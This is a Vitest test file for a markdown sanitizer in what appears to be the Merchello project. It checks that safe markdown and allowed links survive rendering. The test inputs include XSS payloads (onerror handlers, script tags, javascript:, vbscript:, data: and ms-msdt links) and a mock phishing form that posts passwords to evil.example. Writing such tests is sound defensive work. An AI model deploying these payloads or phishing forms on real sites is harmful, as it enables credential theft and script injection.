import { describe, it, expect } from "vitest";
import { renderSafeMarkdownFragment } from "@shared/utils/sanitize-markdown.js";

describe("sanitize-markdown", () => {
  it("prevents DOMPurify title attribute breakout XSS when hardening links", () => {
    const payload = '[link](https://example.com "x><img src=x onerror=alert(1)><b data-test=injected>hi</b>")';
    const fragment = renderSafeMarkdownFragment(payload, { openLinksInNewTab: true });

    const container = document.createElement("div");
    container.appendChild(fragment);

    const anchors = container.querySelectorAll("a");
    expect(anchors.length).toBe(1);

    const anchor = anchors[0];
    expect(anchor.getAttribute("href")).toBe("https://example.com");
    expect(anchor.getAttribute("target")).toBe("_blank");
    expect(anchor.getAttribute("rel")).toBe("noopener noreferrer");
    expect(anchor.getAttribute("title")).toBe("x><img src=x onerror=alert(1)><b data-test=injected>hi</b>");
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
    expect(container.querySelector("[onerror]")).toBeNull();
  });

  it("strips javascript: links and does not add target or rel to stripped anchors", () => {
    const fragment = renderSafeMarkdownFragment("[click](javascript:alert(1))", { openLinksInNewTab: true });
    const container = document.createElement("div");
    container.appendChild(fragment);

    const anchor = container.querySelector("a");
    expect(anchor?.getAttribute("href")).toBeNull();
    expect(anchor?.getAttribute("target")).toBeNull();
    expect(anchor?.getAttribute("rel")).toBeNull();
  });

  it("strips script tags and inline event handlers while preserving safe markdown", () => {
    const fragment = renderSafeMarkdownFragment(
      '**Order note**\nLine 2 <script>alert(1)</script><img src="x" onerror="evil()" /> [Docs](https://merchello.dev)',
      { openLinksInNewTab: true },
    );
    const container = document.createElement("div");
    container.appendChild(fragment);

    expect(container.querySelector("strong")?.textContent).toBe("Order note");
    expect(container.querySelector("br")).not.toBeNull();
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("[onerror]")).toBeNull();

    const anchor = container.querySelector("a");
    expect(anchor?.getAttribute("href")).toBe("https://merchello.dev");
    expect(anchor?.getAttribute("target")).toBe("_blank");
    expect(anchor?.getAttribute("rel")).toBe("noopener noreferrer");
  });

  function renderToContainer(markdown: string): HTMLDivElement {
    const container = document.createElement("div");
    container.appendChild(renderSafeMarkdownFragment(markdown, { openLinksInNewTab: true }));
    return container;
  }

  it("drops credential-phishing forms, overlays, beacons, image maps, and styling hooks from untrusted notes", () => {
    const container = renderToContainer(
      [
        '<div id="overlay" class="umb-modal" style="position:fixed;inset:0;z-index:99999;background:#fff">',
        "<h2>Session expired</h2>",
        '<form action="https://evil.example/collect" method="post">',
        '<input type="password" name="password" placeholder="Re-enter your password">',
        '<button type="submit">Sign in</button>',
        "</form>",
        "</div>",
        "",
        '<img src="https://evil.example/beacon.gif" alt="">',
        "",
        "![tracking pixel](https://evil.example/pixel.png)",
        "",
        '<map name="m"><area shape="rect" coords="0,0,999,999" href="https://evil.example/phish"></map>',
        "",
        '<p style="position:fixed;inset:0" class="x" id="y" data-payload="1" aria-hidden="true">Styled paragraph</p>',
        "",
        '<iframe src="https://evil.example/frame"></iframe><svg><a href="https://evil.example/svg">x</a></svg>',
        '<select><option>a</option></select><textarea>t</textarea><video src="https://evil.example/v.mp4"></video>',
      ].join("\n"),
    );

    expect(
      container.querySelector(
        "form, input, button, select, textarea, img, map, area, iframe, svg, video, div, [style], [class], [id], [name], [action]",
      ),
    ).toBeNull();
    expect(container.querySelector("[data-payload], [aria-hidden]")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");

    // Text content survives as inert text so staff can still read what was submitted.
    expect(container.querySelector("h2")?.textContent).toBe("Session expired");
    expect(container.textContent).toContain("Styled paragraph");
  });

  it("drops protocol-relative, ftp, data, and other non-allow-listed link targets", () => {
    const container = renderToContainer(
      [
        "[proto-relative](//evil.example/a)",
        '<a href="/\\evil.example/b">raw backslash-relative</a>',
        "[ftp](ftp://evil.example/c)",
        "[data](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
        "[vbscript](vbscript:msgbox(1))",
        "[custom](ms-msdt:/id%20PCWDiagnostic)",
        '<a href="//evil.example/raw">raw proto-relative</a>',
        '<a href="FTP://evil.example/raw">raw ftp</a>',
        '<a href=" \tjava\tscript:alert(1)">raw obfuscated</a>',
      ].join("\n\n"),
    );

    const anchors = Array.from(container.querySelectorAll("a"));
    expect(anchors.length).toBe(9);
    for (const anchor of anchors) {
      expect(anchor.hasAttribute("href")).toBe(false);
      expect(anchor.hasAttribute("target")).toBe(false);
      expect(anchor.hasAttribute("rel")).toBe(false);
    }
  });

  it("keeps http, https, mailto, tel, and relative links", () => {
    const container = renderToContainer(
      [
        "[https](https://merchello.dev/docs?a=1&b=2#top)",
        "[http](http://example.com/)",
        "[mail](mailto:support@example.com)",
        "[phone](tel:+441234567890)",
        "[root-relative](/umbraco/section/merchello)",
        "[relative](orders/view?ref=a:b)",
        "[fragment](#notes)",
      ].join("\n\n"),
    );

    expect(Array.from(container.querySelectorAll("a")).map((a) => a.getAttribute("href"))).toEqual([
      "https://merchello.dev/docs?a=1&b=2#top",
      "http://example.com/",
      "mailto:support@example.com",
      "tel:+441234567890",
      "/umbraco/section/merchello",
      "orders/view?ref=a:b",
      "#notes",
    ]);
    for (const anchor of Array.from(container.querySelectorAll("a"))) {
      expect(anchor.getAttribute("target")).toBe("_blank");
      expect(anchor.getAttribute("rel")).toBe("noopener noreferrer");
    }
  });

  it("still renders standard markdown: emphasis, headings, lists, code, quotes, rules, and tables", () => {
    const container = renderToContainer(
      [
        "## Setup",
        "",
        "Some **bold**, *italic*, ~~struck~~ and `inline code` text.",
        "",
        "- first",
        "- second",
        "",
        "3. third step",
        "4. fourth step",
        "",
        "> quoted",
        "",
        "```json",
        '{ "a": 1 }',
        "```",
        "",
        "---",
        "",
        "| Header | Description |",
        "|:------:|-------------|",
        "| `X-Merchello-Topic` | Event type |",
      ].join("\n"),
    );

    expect(container.querySelector("h2")?.textContent).toBe("Setup");
    expect(container.querySelector("strong")?.textContent).toBe("bold");
    expect(container.querySelector("em")?.textContent).toBe("italic");
    expect(container.querySelector("del")?.textContent).toBe("struck");
    expect(container.querySelector("p code")?.textContent).toBe("inline code");
    expect(Array.from(container.querySelectorAll("ul > li")).map((li) => li.textContent)).toEqual(["first", "second"]);
    expect(container.querySelectorAll("ol > li").length).toBe(2);
    expect(container.querySelector("ol")?.getAttribute("start")).toBe("3");
    expect(container.querySelector("blockquote")?.textContent).toContain("quoted");
    expect(container.querySelector("pre > code")?.textContent).toContain('{ "a": 1 }');
    expect(container.querySelector("hr")).not.toBeNull();
    expect(container.querySelectorAll("table thead th").length).toBe(2);
    expect(container.querySelector("table thead th")?.getAttribute("align")).toBe("center");
    expect(container.querySelector("table tbody td code")?.textContent).toBe("X-Merchello-Topic");
    expect(container.querySelector("[class], [style], [id]")).toBeNull();
  });

  it("returns an empty fragment for nullish or empty markdown", () => {
    expect(renderSafeMarkdownFragment(null).childNodes.length).toBe(0);
    expect(renderSafeMarkdownFragment(undefined).childNodes.length).toBe(0);
    expect(renderSafeMarkdownFragment("").childNodes.length).toBe(0);
  });
});
